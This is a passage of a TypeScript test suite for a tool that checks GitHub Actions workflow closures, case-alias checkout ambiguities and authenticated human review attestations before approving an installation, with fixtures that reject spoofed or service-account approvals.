  const action = 'name: Fixture\nruns:\n  using: composite\n  steps:\n    - run: node "$GITHUB_ACTION_PATH/first.js" && node "$GITHUB_ACTION_PATH/second.js"\n      shell: bash\n';
  const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - uses: owner/project/action@${'1'.repeat(40)}\n`,
    programs: [{ id: 'action', path: 'action/action.yml', kind: 'composite-action', content: action },
      { id: 'inline', path: 'action/action.yml', kind: 'shell-program', content: action },
      { id: 'first', path: 'action/first.js', kind: 'node-entrypoint', content: 'console.log("first");' },
      { id: 'second', path: 'action/second.js', kind: 'node-entrypoint', content: 'console.log("second");' }],
    edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' }, { from: 'action', to: 'inline', role: 'run:composite:1' },
      { from: 'inline', to: 'first', role: order === 'ordered' ? 'program:1' : 'program:2' },
      { from: 'inline', to: 'second', role: order === 'ordered' ? 'program:2' : 'program:1' }] });
  if (order === 'ordered') await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview');
  else await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
});
it('does not accept an unresolved matrix, a dynamic shell command or ambiguous action manifests as complete closure', async () => {
  for (const body of ['on: push\njobs:\n  inspect:\n    strategy:\n      matrix:\n        os: [linux, windows]\n    steps: []\n',
    'on: push\njobs:\n  inspect:\n    steps:\n      - run: "$COMMAND"\n',
    'on: push\njobs:\n  inspect:\n    steps:\n      - run: "printf ok > script.js"\n']) {
    await expect(fixture({ workflow: body }).inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  }
  const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - uses: owner/project/action@${'1'.repeat(40)}\n`,
    programs: [{ id: 'action', path: 'action/action.yml', kind: 'composite-action', content: 'runs: {using: composite, steps: []}\n' },
      { id: 'alternate', path: 'action/action.yaml', kind: 'data-file', content: 'runs: {using: composite, steps: []}\n' }],
    edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' }] });
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
});
it('rejects a case-folded alternate Action manifest before trusting checkout execution', async () => {
  const f = nodeAction('console.log("bound action");\n');
  f.files.set('action/ACTION.YAML', 'runs: {using: composite, steps: []}\n');
  const tree = f.retain(f.files);
  f.commits.set(f.proposal.destination.head, tree);
  f.observed.tree = f.document.destination.tree = tree;
  for (const unit of f.document.units) unit.tree = tree;
  f.seal();
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
});
it('binds separate workflow, job and step environment provenance without merging their precedence origins', async () => {
  const f = fixture({ workflow: 'on: push\nenv:\n  LEVEL: root\njobs:\n  inspect:\n    env:\n      LEVEL: job\n    steps:\n      - run: printf "$LEVEL"\n        env:\n          LEVEL: step\n' });
  const source = f.document.units.find(u => u.id === 'workflow-ci')!;
  for (const [job, step, definition, origin] of [['', 0, 'root', 'workflow-env'], ['inspect', 0, 'job', 'job-env'],
    ['inspect', 1, 'step', 'step-env']] as const) {
    const anchor = { workflow: workflowPath, job, step, input: 'env:LEVEL', origin };
    f.document.inputs.push({ id: publisherInventorySha256(anchor), ...anchor,
      sourceFingerprint: publisherInventorySha256({ kind: 'publisher-inventory-input-source',
        source: { repositoryId: source.repositoryId, commit: source.commit, path: source.path, contentSha256: source.contentSha256 },
        definition, effectiveEnvironment: { LEVEL: definition }, callerInputs: {}, variables: {} }) });
  }
  f.seal(); await expect(f.inspect()).resolves.toMatchObject({ approvals: [{ actorId: 17 }] });
  f.document.inputs[0].sourceFingerprint = '0'.repeat(64); f.seal();
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'binding-mismatch' });
});
it('unobserved output selectors, secret-derived behavior and cross-platform environment aliases stay unresolved', async () => {
  for (const body of ['on: push\nenv:\n  SELECTOR: ${{ needs.build.outputs.selector }}\njobs:\n  inspect:\n    steps: []\n',
    'on: push\nenv:\n  SELECTOR: ${{ secrets.SELECTOR }}\njobs:\n  inspect:\n    steps: []\n',
    'on: push\nenv:\n  LEVEL: root\njobs:\n  inspect:\n    env:\n      level: overridden\n    steps: []\n']) {
    const f = fixture({ workflow: body });
    await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
  }
});
it('does not accept executable evidence-PR changes alongside the fixed review document', async () => {
  const f = fixture(), tree = setupInstallationTreeFixture(new Map([['README.md', 'changed executable context\n'],
    [SETUP_PUBLISHER_INVENTORY_PATH, canonicalPublisherInventoryJson(f.document)]]));
  // The reader sees a complete different tree, not a mocked "scope valid" flag.
  f.commits.set(head, tree.root); for (const [sha, value] of tree.trees) f.trees.set(sha, { ...value, tree: value.tree.map(entry => ({ ...entry,
    ...(entry.type === 'blob' ? { size: entry.path === 'README.md' ? 27 : Buffer.byteLength(canonicalPublisherInventoryJson(f.document)) } : {}) })) });
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'review-unavailable' });
  expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
});
it('rejects denied, stale and identity-mismatched reviewer permissions using fresh authenticated reads', async () => {
  for (const permission of [{ permission: 'read', user: { id: 17, login: 'reviewer' } },
    { permission: 'write', user: { id: 99, login: 'reviewer' } }, { permission: 'write', user: { id: 17, login: 'another-user' } }]) {
    const f = fixture(); f.setPermission(permission);
    await expect(f.inspect()).rejects.toThrow();
  }
  const f = fixture(); await f.inspect(); f.setPermission({ permission: 'none', user: { id: 17, login: 'reviewer' } });
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'review-required' });
  expect(f.request.mock.calls.filter(([r]) => r.endsWith('/permission'))).toHaveLength(2);
});
it('checks review pagination and immutable Git response integrity instead of returning partial authority', async () => {
  const f = fixture(), root = f.document.destination.tree, before = f.trees.get(root) as Record<string, unknown>;
  f.trees.set(root, { ...before, truncated: true });
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
});


it.each([
  { name: 'upper owner cannot retain stale root', coordinate: 'ACTIONS/checkout', scenario: 'stale', allowed: false },
  { name: 'upper repository cannot retain stale root', coordinate: 'actions/CHECKOUT', scenario: 'stale', allowed: false },
  { name: 'mixed coordinate cannot retain stale root', coordinate: 'AcTiOnS/ChEcKoUt', scenario: 'stale', allowed: false },
  { name: 'upper initial checkout establishes actual workspace', coordinate: 'ACTIONS/CHECKOUT', scenario: 'initial', allowed: true },
  { name: 'mixed initial checkout establishes actual workspace', coordinate: 'AcTiOnS/ChEcKoUt', scenario: 'initial', allowed: true },
  { name: 'same immutable source remains supported', coordinate: 'ACTIONS/CHECKOUT', scenario: 'same', allowed: true },
  { name: 'upper replacement binds reviewed replacement', coordinate: 'ACTIONS/CHECKOUT', scenario: 'replacement', allowed: true },
  { name: 'mixed replacement binds reviewed replacement', coordinate: 'AcTiOnS/ChEcKoUt', scenario: 'replacement', allowed: true },
  { name: 'lowercase stale rejection remains supported', coordinate: 'actions/checkout', scenario: 'stale', allowed: false },
  { name: 'case-variant later checkout invalidates local post', coordinate: 'ACTIONS/CHECKOUT', scenario: 'post', allowed: false },
  { name: 'unrelated case-variant checkout preserves local post', coordinate: 'AcTiOnS/ChEcKoUt', scenario: 'post-unrelated', allowed: true },
  { name: 'case folding does not admit an unpinned action', coordinate: 'ACTIONS/CHECKOUT', scenario: 'unpinned', allowed: false },
] as const)('publisher-inventory-C29: review-73c checkout coordinate, $name', async row => {
  const base = '1'.repeat(40), replacement = '4'.repeat(40), pin = '9'.repeat(40);
  const firstOnly = row.scenario === 'initial';
  const post = row.scenario === 'post' || row.scenario === 'post-unrelated';
  const f = orderedWorkspaceFixture({
    checkouts: firstOnly || post ? [{ ref: base }] : [{ ref: base }, { ref: row.scenario === 'same' ? base : replacement }],
    checkoutCoordinates: firstOnly ? [row.coordinate] : ['actions/checkout', row.coordinate],
    ...(row.scenario === 'unpinned' && { checkoutActionPins: [pin, 'main'] }),
    binding: row.scenario === 'replacement' ? 'replacement' : 'base',
    ...(post && { post: true, afterCheckout: { ref: replacement, ...(row.scenario === 'post-unrelated' && { path: 'elsewhere' }) } }),
  });
  if (row.allowed) await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  else {
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: expect.stringMatching(/^(?:binding-mismatch|unresolved-closure)$/u) });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
  }
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});


it.each([
  { name: 'exact actor-bound personal attestation', actorId: 17, login: 'reviewer', version: 2,
    attestation: 'independent-human-personal-review', claimedActorId: 17, allowed: true },
  { name: 'service User with only old compatibility statement', actorId: 18, login: 'release-service', version: 1,
    attestation: '', claimedActorId: 18, allowed: false },
  { name: 'service User explicitly identifies automated review', actorId: 18, login: 'release-service', version: 2,
    attestation: 'service-account', claimedActorId: 18, allowed: false },
  { name: 'another actor copies the personal reviewer statement', actorId: 18, login: 'release-service', version: 2,
    attestation: 'independent-human-personal-review', claimedActorId: 17, allowed: false },
] as const)('publisher-inventory-C11: review-73c authenticated personal attestation, $name', async row => {
  // Controlled provider DTOs exercise the actual reader, not an observed real human review.
  const f = fixture();
  const statement: Record<string, unknown> = { kind: 'bugbot-publisher-inventory-review', decision: 'compatible',
    documentSha256: f.locator.documentSha256, destinationRepositoryId: f.document.destination.repositoryId,
    destinationHead: f.document.destination.head, publisherContractSha256: f.document.publisher.contractSha256 };
  if (row.version === 2) { statement.reviewerActorId = row.claimedActorId; statement.reviewerAttestation = row.attestation; }
  const body = `<!-- copilot:publisher-inventory-review:v${row.version} -->\n${JSON.stringify(statement)}\n`
    + `<!-- /copilot:publisher-inventory-review:v${row.version} -->`;
  f.setPermission({ permission: 'write', user: { id: row.actorId, login: row.login } });
  f.setReviews([{ id: 101, user: { id: row.actorId, login: row.login, type: 'User' }, state: 'APPROVED',
    submitted_at: '2026-11-28T00:00:00Z', commit_id: f.locator.head, body }]);
  if (row.allowed) {
    const observed = await f.inspectComplete();
    expect(observed.inspection.installation.inventoryReview?.approvals).toEqual([{ reviewId: 101, actorId: 17, actorLogin: 'reviewer' }]);
    expect(planSetupPublisherInstallation(f.proposal, observed.inspection, '11111111-1111-4111-8111-111111111111').status).toBe('review');
  } else await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'review-required' });
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(true);
  expect(f.request.mock.calls.some(([route, p]) => route.endsWith('/permission') && p.username === row.login)).toBe(true);
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});


it.each([
  {"name": "later lowercase alias cannot retain earlier source", "first": "Folder", "later": "folder", "requested": "Folder/local", "binding": "base", "same": false, "post": false, "postImport": false, "root": false, "allowed": false},
  {"name": "later uppercase alias cannot retain earlier source", "first": "folder", "later": "FOLDER", "requested": "folder/local", "binding": "base", "same": false, "post": false, "postImport": false, "root": false, "allowed": false},
  {"name": "nested prefix alias cannot retain earlier source", "first": "Root/Tools", "later": "root/tools", "requested": "Root/Tools/local", "binding": "base", "same": false, "post": false, "postImport": false, "root": false, "allowed": false},
  {"name": "exact later lowercase checkout binds replacement", "first": "Folder", "later": "folder", "requested": "folder/local", "binding": "replacement", "same": false, "post": false, "postImport": false, "root": false, "allowed": true},
  {"name": "exact later uppercase checkout binds replacement", "first": "folder", "later": "FOLDER", "requested": "FOLDER/local", "binding": "replacement", "same": false, "post": false, "postImport": false, "root": false, "allowed": true},
  {"name": "same immutable source stays unambiguous across spellings", "first": "Folder", "later": "folder", "requested": "Folder/local", "binding": "base", "same": true, "post": false, "postImport": false, "root": false, "allowed": true},
  {"name": "unrelated checkout preserves prior source", "first": "Folder", "later": "other", "requested": "Folder/local", "binding": "base", "same": false, "post": false, "postImport": false, "root": false, "allowed": true},
  {"name": "exact stale overwrite still rejects", "first": "Folder", "later": "Folder", "requested": "Folder/local", "binding": "base", "same": false, "post": false, "postImport": false, "root": false, "allowed": false},
  {"name": "exact replacement still resolves", "first": "Folder", "later": "Folder", "requested": "Folder/local", "binding": "replacement", "same": false, "post": false, "postImport": false, "root": false, "allowed": true},
  {"name": "a later alias invalidates registered post metadata", "first": "Folder", "later": "folder", "requested": "Folder/local", "binding": "base", "same": false, "post": true, "postImport": false, "root": false, "allowed": false},
  {"name": "a later alias invalidates registered post imports", "first": "Folder", "later": "folder", "requested": "Folder/local", "binding": "base", "same": false, "post": true, "postImport": true, "root": false, "allowed": false},
  {"name": "same source post remains supported", "first": "Folder", "later": "folder", "requested": "Folder/local", "binding": "base", "same": true, "post": true, "postImport": false, "root": false, "allowed": true},
  {"name": "case-variant nested replacement cannot retain parent binding", "first": "Root", "later": "root/local", "requested": "Root/local", "binding": "base", "same": false, "post": false, "postImport": false, "root": false, "allowed": false},
  {"name": "exact nested replacement binds its actual root", "first": "Root", "later": "root/local", "requested": "root/local", "binding": "replacement", "same": false, "post": false, "postImport": false, "root": true, "allowed": true},
] as const)('publisher-inventory-C29: review-a37 portable checkout, $name', async row => {
  const base = '1'.repeat(40), replacement = row.same ? base : '4'.repeat(40);
  const first = { ref: base, path: row.first }, later = { ref: replacement, path: row.later };
  const f = orderedWorkspaceFixture({ checkouts: row.post ? [first] : [first, later],
    localUsesPath: row.requested, runner: 'windows-latest', binding: row.binding,
    replacementActionAtRoot: row.root, post: row.post, postImport: row.postImport,
    ...(row.post ? { afterCheckout: later } : {}) });
  if (row.allowed) await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  else {
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: expect.stringMatching(/^(?:binding-mismatch|unresolved-closure)$/u) });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
  }
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});


it.each([
  {"name": "case-alias data filename remains unresolved", "path": "action/flags.json", "alternative": "action/FLAGS.json", "allowed": false, "stage": "main", "sameContents": false},
  {"name": "mixed-case data filename remains unresolved", "path": "action/flags.json", "alternative": "action/FlAgS.json", "allowed": false, "stage": "main", "sameContents": false},
  {"name": "data-only parent directory alias remains unresolved", "path": "action/assets/flags.json", "alternative": "action/Assets/flags.json", "allowed": false, "stage": "main", "sameContents": false},
  {"name": "nested data-only directory alias remains unresolved", "path": "action/assets/nested/flags.json", "alternative": "action/assets/NESTED/flags.json", "allowed": false, "stage": "main", "sameContents": false},
  {"name": "case-alias JSON extension remains unresolved", "path": "action/flags.json", "alternative": "action/flags.JSON", "allowed": false, "stage": "main", "sameContents": false},
  {"name": "unique JSON source remains supported", "path": "action/flags.json", "alternative": "", "allowed": true, "stage": "main", "sameContents": false},
  {"name": "unrelated sibling filename stays supported", "path": "action/flags.json", "alternative": "action/other.json", "allowed": true, "stage": "main", "sameContents": false},
  {"name": "identical bytes do not erase ambiguous checkout spelling", "path": "action/flags.json", "alternative": "action/FLAGS.json", "allowed": false, "stage": "main", "sameContents": true},
  {"name": "unrelated directory stays supported", "path": "action/assets/flags.json", "alternative": "action/other/flags.json", "allowed": true, "stage": "main", "sameContents": false},
  {"name": "non-JSON data remains outside the profile", "path": "action/flags.txt", "alternative": "", "allowed": false, "stage": "main", "sameContents": false},
  {"name": "pre entrypoint imports require checkout-safe data", "path": "action/flags.json", "alternative": "action/FLAGS.json", "allowed": false, "stage": "pre", "sameContents": false},
  {"name": "post entrypoint imports require checkout-safe data", "path": "action/flags.json", "alternative": "action/FLAGS.json", "allowed": false, "stage": "post", "sameContents": false},
] as const)('publisher-inventory-C27: review-a37 JSON checkout, $name', async row => {
  const entryPath = row.stage === 'main' ? 'action/main.js' : `action/${row.stage}.js`;
  const relative = row.path.slice('action/'.length), content = '{"enabled":true}\n';
  const imported = `const flags = require('./${relative}'); module.exports = flags.enabled;\n`;
  const manifest = 'runs:\n  using: node24\n  main: main.js\n' + (row.stage === 'main' ? '' : `  ${row.stage}: ${row.stage}.js\n`);
  const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    runs-on: windows-latest\n    steps:\n      - uses: owner/project/action@${'1'.repeat(40)}\n`,
    programs: [{ id: 'action', path: 'action/action.yml', kind: 'action', content: manifest },
      { id: 'main', path: 'action/main.js', kind: 'node-entrypoint', content: row.stage === 'main' ? imported : 'module.exports = true;\n' },
      ...(row.stage === 'main' ? [] : [{ id: row.stage, path: entryPath, kind: 'node-entrypoint' as const, content: imported }]),
      { id: 'data', path: row.path, kind: 'data-file', content }],
    edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' }, { from: 'action', to: 'main', role: 'main' },
      ...(row.stage === 'main' ? [] : [{ from: 'action', to: row.stage, role: row.stage }]),
      { from: row.stage === 'main' ? 'main' : row.stage, to: 'data', role: 'import:1' }] });
  if (row.alternative) {
    f.files.set(row.alternative, row.sameContents ? content : '{"enabled":false}\n');
    const tree = f.retain(f.files); f.commits.set(f.proposal.destination.head, tree);
    f.document.destination.tree = f.observed.tree = tree;
    for (const unit of f.document.units) unit.tree = tree;
    f.seal();
  }
  if (row.allowed) await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  else {
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
  }
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});


it.each([
  { name: 'listed personal reviewer', actorId: 17, login: 'reviewer', permission: 'write', missing: false, allowed: true },
  { name: 'unlisted service User with write', actorId: 19, login: 'release-service', permission: 'write', missing: false, allowed: false },
  { name: 'unlisted service User with admin', actorId: 19, login: 'release-service', permission: 'admin', missing: false, allowed: false },
  { name: 'personal claim without trusted source policy', actorId: 17, login: 'reviewer', permission: 'write', missing: true, allowed: false },
] as const)('publisher-inventory-C63: review-a37 authenticated human policy, $name', async row => {
  const f = fixture({ ...(row.missing ? { humanPolicy: null } : {}) });
  const statement = { kind: 'bugbot-publisher-inventory-review', decision: 'compatible', documentSha256: f.locator.documentSha256,
    destinationRepositoryId: f.document.destination.repositoryId, destinationHead: f.document.destination.head,
    publisherContractSha256: f.document.publisher.contractSha256, reviewerActorId: row.actorId,
    reviewerAttestation: 'independent-human-personal-review' };
  const body = '<!-- copilot:publisher-inventory-review:v2 -->\n' + JSON.stringify(statement)
    + '\n<!-- /copilot:publisher-inventory-review:v2 -->';
  f.setReviews([{ id: 101, user: { id: row.actorId, login: row.login, type: 'User' }, state: 'APPROVED',
    submitted_at: '2026-11-28T00:00:00Z', commit_id: f.locator.head, body }]);
  f.setPermission({ permission: row.permission, user: { id: row.actorId, login: row.login } });
  if (row.allowed) {
    const result = await f.inspectComplete();
    expect(result.inspection.installation.inventoryReview?.approvals).toEqual([{ reviewId: 101, actorId: 17, actorLogin: 'reviewer' }]);
  } else await expect(f.inspectComplete()).rejects.toMatchObject({ reason: row.missing ? 'review-unavailable' : 'review-required' });
  if (row.missing) expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
  else {
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(true);
    expect(f.request.mock.calls.some(([route, values]) => route.endsWith('/permission') && values.username === row.login)).toBe(true);
  }
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});


it.each(['noncanonical', 'malformed', 'empty', 'unlisted', 'bad-blob', 'mode', 'directory', 'policy-in-review', 'body-self-enrollment'] as const)(
  'publisher-inventory-C63: review-a37 independent policy source, %s', async mode => {
    const value = { humanReviewerActorIds: mode === 'empty' ? [] : mode === 'unlisted' ? [19] : [17, 18],
      kind: 'bugbot-publisher-human-reviewer-policy', schemaVersion: 1 };
    const canonical = JSON.stringify(value, null, 2) + '\n';
    const raw = mode === 'malformed' ? '{' : mode === 'noncanonical' ? canonical.trimEnd() : canonical;
    const f = fixture({ humanPolicy: mode === 'policy-in-review' || mode === 'directory' ? null : raw,
      humanPolicyMode: mode === 'mode' ? '100755' : '100644' });
    if (mode === 'directory') {
      f.files.set(`${SETUP_PUBLISHER_HUMAN_REVIEW_POLICY_PATH}/child.json`, '{}\n');
      const tree = f.retain(f.files); f.commits.set(f.proposal.destination.head, tree);
      f.document.destination.tree = f.observed.tree = tree;
      for (const unit of f.document.units) unit.tree = tree;
      f.seal();
    }
    if (mode === 'bad-blob') {
      const sha = blob(raw), original = f.blobs.get(sha) as Record<string, unknown>;
      f.blobs.set(sha, { ...original, content: Buffer.from('Controlled invalid policy transport bytes.').toString('base64') });
    }
    if (mode === 'policy-in-review') f.addReviewFile(SETUP_PUBLISHER_HUMAN_REVIEW_POLICY_PATH, canonical);
    if (mode === 'body-self-enrollment') {
      const statement = { kind: 'bugbot-publisher-inventory-review', decision: 'compatible', documentSha256: f.locator.documentSha256,
        destinationRepositoryId: f.document.destination.repositoryId, destinationHead: f.document.destination.head,
        publisherContractSha256: f.document.publisher.contractSha256, reviewerActorId: 19,
        reviewerAttestation: 'independent-human-personal-review' };
      const body = '<!-- copilot:publisher-inventory-review:v2 -->\n' + JSON.stringify(statement)
        + '\n<!-- /copilot:publisher-inventory-review:v2 -->\n\nReviewer-provided policy: '
        + JSON.stringify({ ...value, humanReviewerActorIds: [19] });
      f.setReviews([{ id: 101, user: { id: 19, login: 'release-service', type: 'User' }, state: 'APPROVED',
        submitted_at: '2026-11-28T00:00:00Z', commit_id: f.locator.head, body }]);
      f.setPermission({ permission: 'write', user: { id: 19, login: 'release-service' } });
    }
    const inspected = f.inspectComplete();
    const authorityReached = mode === 'unlisted' || mode === 'body-self-enrollment';
    await expect(inspected).rejects.toMatchObject({ reason: authorityReached ? 'review-required' : 'review-unavailable' });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(authorityReached);
    if (authorityReached) expect(f.request.mock.calls.some(([route]) => route.endsWith('/permission'))).toBe(true);
    expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
  });


function variableUsageFixture(row: { mode: string; available: boolean; needs: boolean }) {
  const basic = 'on: push\njobs:\n  inspect:\n    steps:\n      - run: printf reviewed\n        shell: bash\n';
  let workflow = basic;
  const mode = row.mode;
  if (mode === 'workflow-comment') workflow = '# inert vars text\n' + basic;
  if (mode === 'workflow-name') workflow = 'name: vars\n' + basic;
  if (mode === 'job-name') workflow = basic.replace('  inspect:\n', '  inspect:\n    name: vars\n');
  if (mode === 'step-name') workflow = basic.replace('        shell: bash\n', '        shell: bash\n        name: vars\n');
  if (mode === 'step-id') workflow = basic.replace('        shell: bash\n', '        shell: bash\n        id: vars\n');
  if (mode === 'shell-literal') workflow = basic.replace('printf reviewed', 'printf vars');
  if (mode === 'condition-literal') workflow = basic.replace('  inspect:\n', '  inspect:\n    if: "\'vars\' == \'vars\'"\n');
  if (mode === 'condition-env-property') workflow = 'env: {vars: public}\n' + basic.replace('  inspect:\n', '  inspect:\n    if: "env.vars == \'public\'"\n');
  if (mode === 'real-condition') workflow = basic.replace('  inspect:\n', '  inspect:\n    if: vars.MODE == \'observe\'\n');
  if (mode === 'concurrency-literal') workflow = 'concurrency: vars\n' + basic;
  if (mode === 'concurrency-expression-literal') workflow = 'concurrency: "gate-${{ format(\'vars-{0}\', \'public\') }}"\n' + basic;
  if (mode === 'real-concurrency') workflow = 'concurrency: "gate-${{ format(\'group-{0}\', vars.MODE) }}"\n' + basic;
  let f: ReturnType<typeof fixture>;
  if (mode.startsWith('action-') || mode === 'provided-default' || mode === 'real-pre-condition') {
    const file = mode === 'action-file-name' ? 'vars.js' : 'main.js';
    const defaults = mode === 'action-input-name' ? 'inputs:\n  vars:\n    description: Inert declared input without a default\n'
      : mode === 'provided-default' ? 'inputs:\n  mode:\n    default: ${{ vars.MODE }}\n' : '';
    const extra = mode === 'action-name' ? 'name: vars\n' : mode === 'action-description' ? 'description: vars\n' : '';
    const manifest = extra + defaults + 'runs:\n  using: node24\n  main: ' + file + '\n'
      + (mode === 'real-pre-condition' ? '  pre: pre.js\n  pre-if: vars.MODE == \'observe\'\n' : '');
    workflow = `on: push\njobs:\n  inspect:\n    steps:\n      - uses: owner/project/action@${'1'.repeat(40)}\n`
      + (mode === 'provided-default' ? '        with: {mode: provided}\n' : '');
    f = fixture({ workflow, programs: [{ id: 'action', path: 'action/action.yml', kind: 'action', content: manifest },
      { id: 'main', path: 'action/' + file, kind: 'node-entrypoint', content: 'module.exports = true;\n' },
      ...(mode === 'real-pre-condition' ? [{ id: 'pre', path: 'action/pre.js', kind: 'node-entrypoint' as const, content: 'module.exports = true;\n' }] : [])],
      edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' }, { from: 'action', to: 'main', role: 'main' },
        ...(mode === 'real-pre-condition' ? [{ from: 'action', to: 'pre', role: 'pre' }] : [])] });
    if (mode === 'provided-default') {
      const unit = f.document.units.find(u => u.id === 'workflow-ci')!;
      const anchor = { workflow: workflowPath, job: 'inspect', step: 1, input: 'with:mode', origin: 'literal' as const };
      f.document.inputs.push({ id: publisherInventorySha256(anchor), ...anchor, sourceFingerprint: publisherInventorySha256({
        kind: 'publisher-inventory-input-source', source: { repositoryId: unit.repositoryId, commit: unit.commit,
          path: unit.path, contentSha256: unit.contentSha256 }, definition: 'provided', effectiveEnvironment: {}, callerInputs: {}, variables: {} }) });
      f.seal();
    }
  } else if (mode === 'real-namespace-env') f = variableFixture();
  else f = fixture({ workflow });
  if (mode === 'condition-env-property') bindRootEnvironment(f, { vars: 'public' });
  if (row.needs && mode !== 'real-namespace-env') bindVariableContext(f, {});
  const original = f.request.getMockImplementation()!;
  f.request.mockImplementation(async (route, parameters) => {
    if (route === 'GET /repos/{owner}/{repo}/actions/organization-variables' || route === 'GET /repos/{owner}/{repo}/actions/variables') {
      if (!row.available) throw new Error('Controlled unavailable Variable namespace');
      return { data: { total_count: 0, variables: [] } };
    }
    return original(route, parameters);
  });
  return f;
}

it.each([
  {
    "name": "workflow-comment without Variable access",
    "mode": "workflow-comment",
    "available": false,
    "needs": false,
    "allowed": true
  },
  {
    "name": "workflow-name without Variable access",
    "mode": "workflow-name",
    "available": false,
    "needs": false,
    "allowed": true
  },
  {
    "name": "job-name without Variable access",
    "mode": "job-name",
    "available": false,
    "needs": false,
    "allowed": true
  },
  {
    "name": "step-name without Variable access",
    "mode": "step-name",
    "available": false,
    "needs": false,
    "allowed": true
  },
  {
    "name": "step-id without Variable access",
    "mode": "step-id",
    "available": false,
    "needs": false,
    "allowed": true
  },
  {
    "name": "shell-literal without Variable access",
    "mode": "shell-literal",
    "available": false,
    "needs": false,
    "allowed": true
  },
  {
    "name": "action-name without Variable access",
    "mode": "action-name",
    "available": false,
    "needs": false,
    "allowed": true
  },
  {
    "name": "action-description without Variable access",
    "mode": "action-description",
    "available": false,
    "needs": false,
    "allowed": true
  },
  {
    "name": "action-input-name without Variable access",
    "mode": "action-input-name",
    "available": false,
    "needs": false,
    "allowed": true
  },
  {
    "name": "action-file-name without Variable access",
    "mode": "action-file-name",
    "available": false,
    "needs": false,
    "allowed": true
  },
  {
    "name": "condition-literal without Variable access",
    "mode": "condition-literal",
    "available": false,
    "needs": false,
    "allowed": true
  },
  {
    "name": "condition-env-property without Variable access",
    "mode": "condition-env-property",
    "available": false,
    "needs": false,
    "allowed": true
  },
  {
    "name": "provided-default without Variable access",
    "mode": "provided-default",
    "available": false,
    "needs": false,
    "allowed": true
  },
  {
    "name": "concurrency-literal without Variable access",
    "mode": "concurrency-literal",
    "available": false,
    "needs": false,
    "allowed": true
  },
  {
    "name": "concurrency-expression-literal without Variable access",
    "mode": "concurrency-expression-literal",
    "available": false,
    "needs": false,
    "allowed": true
  },
  {
    "name": "workflow-comment with available Variables",
    "mode": "workflow-comment",
    "available": true,
    "needs": false,
    "allowed": true
  },
  {
    "name": "provided-default with available Variables",
    "mode": "provided-default",
    "available": true,
    "needs": false,
    "allowed": true
  },
  {
    "name": "real-condition unavailable namespace",
    "mode": "real-condition",
    "available": false,
    "needs": true,
    "allowed": false
  },
  {
    "name": "real-condition complete namespace",
    "mode": "real-condition",
    "available": true,
    "needs": true,
    "allowed": true
  },
  {
    "name": "real-namespace-env unavailable namespace",
    "mode": "real-namespace-env",
    "available": false,
    "needs": true,
    "allowed": false
  },
  {
    "name": "real-namespace-env complete namespace",
    "mode": "real-namespace-env",
    "available": true,
    "needs": true,
    "allowed": true
  },
  {
    "name": "real-concurrency unavailable namespace",
    "mode": "real-concurrency",
    "available": false,
    "needs": true,
    "allowed": false
  },
  {
    "name": "real-concurrency complete namespace",
    "mode": "real-concurrency",
    "available": true,
    "needs": true,
    "allowed": true
  },
  {
    "name": "real-pre-condition unavailable namespace",
    "mode": "real-pre-condition",
    "available": false,
    "needs": true,
    "allowed": false
  },
  {
    "name": "real-pre-condition complete namespace",
    "mode": "real-pre-condition",
    "available": true,
    "needs": true,
    "allowed": true
  }
] as const)('publisher-inventory-C30: review-d2c variable dependency, $name', async row => {
  const f = variableUsageFixture(row);
  if (row.mode === 'workflow-comment') expect(f.files.get(workflowPath)).toContain('# inert vars text');
  if (row.allowed) await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  else await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  const variableReads = f.request.mock.calls.filter(([route]) => route.endsWith('/actions/variables') || route.endsWith('/actions/organization-variables'));
